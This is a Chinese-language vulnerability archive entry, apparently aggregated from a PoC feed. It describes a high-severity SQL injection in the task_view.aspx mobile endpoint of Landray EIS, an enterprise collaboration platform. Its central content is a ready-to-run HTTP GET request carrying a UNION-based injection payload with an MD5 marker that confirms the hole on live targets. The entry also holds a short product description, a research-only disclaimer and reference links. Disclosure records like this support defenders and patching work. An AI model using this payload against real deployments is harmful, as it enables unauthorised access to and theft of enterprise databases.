---
title: 蓝凌EIS /mobileapp/Task/task_view.aspx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 蓝凌
product: 蓝凌EIS
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/IKQFEXDr4A6Fz48v-meTVZvonErswXeUgQqXOMgLT6pR0-Dgr21D25HXxdM8zrmxbvmx51ngy3UjSlKWoTImZuf7U3ebjtZ7NK1A3wmkx5sg
references:
- https://xsx.tw/exploit/3430/
- https://cn-sec.com/archives/2644639.html
- https://www.ddpoc.com/DVB-2023-5373.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0rpt_listreport_definefield.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/landray-eis-fl_define_edit-sqli.html
- https://blog.csdn.net/qq_36618918/article/details/135485555
- https://cn-sec.com/archives/3610199.html
---

# 蓝凌EIS /mobileapp/Task/task_view.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IKQFEXDr4A6Fz48v-meTVZvonErswXeUgQqXOMgLT6pR0-Dgr21D25HXxdM8zrmxbvmx51ngy3UjSlKWoTImZuf7U3ebjtZ7NK1A3wmkx5sg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

蓝凌EIS（Landray EIS）是深圳市蓝凌软件股份有限公司推出的一款企业级智慧协同平台，是大型企业数字化转型的首选平台。该产品采用多层架构设计，涵盖协同办公、流程管理、知识管理、财务管理等核心业务模块，支持多组织、多账簿的复杂业务场景，广泛应用于制造、能源、交通、金融等国民经济重点行业。蓝凌EIS /mobileapp/Task/task_view.aspx 接口存在SQL注入漏洞，攻击者可获取数据库敏感信息。

## PoC

```http
GET /mobileapp/Task/task_view.aspx?id=1+UNION+ALL+SELECT+NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,sys.fn_sqlvarbasetostr(HashBytes('MD5','5345')),NULL,NULL--+muVwfDUP HTTP/1.1
```

独立文件：[`pocs/2026/2026_蓝凌eis-mobileapp-task-task-view-aspx-sql-注入漏洞.http`](../../pocs/2026/2026_蓝凌eis-mobileapp-task-task-view-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://xsx.tw/exploit/3430/
- https://cn-sec.com/archives/2644639.html
- https://www.ddpoc.com/DVB-2023-5373.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0rpt_listreport_definefield.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/landray-eis-fl_define_edit-sqli.html
- https://blog.csdn.net/qq_36618918/article/details/135485555
- https://cn-sec.com/archives/3610199.html
